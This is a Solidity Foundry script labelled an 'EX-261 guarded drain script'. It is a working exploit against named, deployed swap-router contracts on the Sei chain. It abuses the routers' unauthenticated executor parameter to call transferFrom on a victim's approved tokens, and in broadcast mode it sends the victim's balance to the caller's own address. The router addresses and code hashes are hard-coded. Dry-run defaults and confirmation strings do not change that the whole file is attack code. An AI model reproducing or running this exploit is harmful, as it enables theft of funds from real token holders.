// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface Vm {
    function envOr(string calldata, bool) external view returns (bool);
    function envOr(string calldata, address) external view returns (address);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function envOr(string calldata, uint256) external view returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function envUint(string calldata) external view returns (uint256);
    function envAddress(string calldata) external view returns (address);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

interface IKameV1 {
    struct SwapParams {
        address srcToken;
        address dstToken;
        uint256 amount;
        uint256 minReturnAmount;
        address payable executor;
        bytes executeParams;
        bytes extraDatas;
    }
    function swap(SwapParams calldata params) external payable returns (uint256);
    function owner() external view returns (address);
}

interface IKameV2 {
    struct SwapParams {
        address srcToken;
        address dstToken;
        uint256 amount;
        address payable executor;
        bytes executeParams;
        bytes extraData;
    }
    function swap(SwapParams calldata params) external payable returns (uint256);
    function owner() external view returns (address);
}

/// @title EX-261 guarded drain script (NO-GO package; all known residual victims are drained).
/// @notice Caller-supplied router executor is unauthenticated. This script is intentionally guarded:
/// dry-run default, broadcast requires PRIVATE_KEY plus explicit confirmations, and it aborts when
/// the selected victim has zero live balance or insufficient allowance.
/// Env: RPC_URL (used by forge --rpc-url), ROUTER_VERSION=v1|v2|v2_alt, TOKEN, VICTIM, AMOUNT optional,
///      RECIPIENT optional, DRY_RUN default true, PRIVATE_KEY (broadcast only),
///      CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX261, ACKNOWLEDGE_NO_GO=YES_I_ACCEPT_ZERO_RESIDUAL.
contract EX261Drain {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ARACHNID = 0x4e59b44847b379578588920cA78FbF26c0B4956C;

    event Executed(address indexed router, address token, address victim, address recipient, uint256 amount, uint256 returnAmount);

    function _cfg(string memory version)
        internal
        pure
        returns (address router, bytes32 codeHash, bool isV1)
    {
        bytes32 h = keccak256(bytes(version));
        if (h == keccak256("v1")) {
            return (
                0x1415E8eeC45DAE07E7bBdf57A88ea0a309233617,
                0x228d517509b38eff4ddb0a82fa8365ef182b71119b43a0d1a70d8cedb93d514d,
                true
            );
        }
        if (h == keccak256("v2")) {
            return (
                0x14bb98581Ac1F1a43fD148db7d7D793308Dc4d80,
                0x39f393386fe428a7ffbe810ec515a563300bd085d0e32fe53d0653840990900a,
                false
            );
        }
        if (h == keccak256("v2_alt")) {
            return (
                0x9B3Efd04E573cC674AaDb32679d6cCeE24502917,
                0xa55b11e2fea5aa0911c2b21b3711076fd414a7c12405ce0cdc9725813f0c2590,
                false
            );
        }
        revert("unknown ROUTER_VERSION");
    }

    function run() external {
        bool dry = vm.envOr("DRY_RUN", true);
        require(block.chainid == 1329, "chainId != Sei 1329");
        string memory version = vm.envOr("ROUTER_VERSION", string("v1"));
        (address router, bytes32 expectedHash, bool isV1) = _cfg(version);
        require(router.code.length > 0, "router has no code");
        require(keccak256(router.code) == expectedHash, "router codehash mismatch");
        require(IKameV1(router).owner() == ARACHNID, "router owner != Arachnid (locked)");

        address token = vm.envAddress("TOKEN");
        address victim = vm.envAddress("VICTIM");
        uint256 liveBal = IERC20(token).balanceOf(victim);
        uint256 amount = vm.envOr("AMOUNT", liveBal);
        require(amount > 0, "NO LIVE VICTIM BALANCE (zero-residual NO-GO)");
        require(liveBal >= amount, "victim balance < amount");
        require(IERC20(token).allowance(victim, router) >= amount, "allowance < amount");

        bytes memory executeParams = abi.encodeWithSelector(
            bytes4(keccak256("transferFrom(address,address,uint256)")), victim, address(this), amount
        );

        if (dry) {
            address recipient = vm.envOr("RECIPIENT", address(0x000000000000000000000000000000000000bEEF));
            executeParams = abi.encodeWithSelector(
                bytes4(keccak256("transferFrom(address,address,uint256)")), victim, recipient, amount
            );
            uint256 ret;
            if (isV1) {
                ret = IKameV1(router).swap(
                    IKameV1.SwapParams({
                        srcToken: address(0), dstToken: address(0), amount: 0, minReturnAmount: 1,
                        executor: payable(token), executeParams: executeParams, extraDatas: ""
                    })
                );
            } else {
                ret = IKameV2(router).swap(
                    IKameV2.SwapParams({
                        srcToken: address(0), dstToken: address(0), amount: 0,
                        executor: payable(token), executeParams: executeParams, extraData: ""
                    })
                );
            }
            require(ret == 1, "returnAmount != 1");
            emit Executed(router, token, victim, recipient, amount, ret);
        } else {
            require(
                keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) == keccak256("YES_I_UNDERSTAND_EX261"),
                "set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX261"
            );
            require(
                keccak256(bytes(vm.envString("ACKNOWLEDGE_NO_GO"))) == keccak256("YES_I_ACCEPT_ZERO_RESIDUAL"),
                "NO-GO package; set ACKNOWLEDGE_NO_GO=YES_I_ACCEPT_ZERO_RESIDUAL"
            );
            uint256 pk = vm.envUint("PRIVATE_KEY");
            address recipient = vm.addr(pk);
            address requestedRecipient = vm.envOr("RECIPIENT", recipient);
            require(requestedRecipient == recipient, "RECIPIENT != PRIVATE_KEY address");
            executeParams = abi.encodeWithSelector(
                bytes4(keccak256("transferFrom(address,address,uint256)")), victim, recipient, amount
            );
            uint256 ret;
            vm.startBroadcast(pk);
            if (isV1) {
                ret = IKameV1(router).swap(
                    IKameV1.SwapParams({
                        srcToken: address(0), dstToken: address(0), amount: 0, minReturnAmount: 1,
                        executor: payable(token), executeParams: executeParams, extraDatas: ""
                    })
                );
            } else {
                ret = IKameV2(router).swap(
                    IKameV2.SwapParams({
                        srcToken: address(0), dstToken: address(0), amount: 0,
                        executor: payable(token), executeParams: executeParams, extraData: ""
                    })
                );
            }
            vm.stopBroadcast();
            require(ret == 1, "returnAmount != 1");
            emit Executed(router, token, victim, recipient, amount, ret);
        }
    }
}
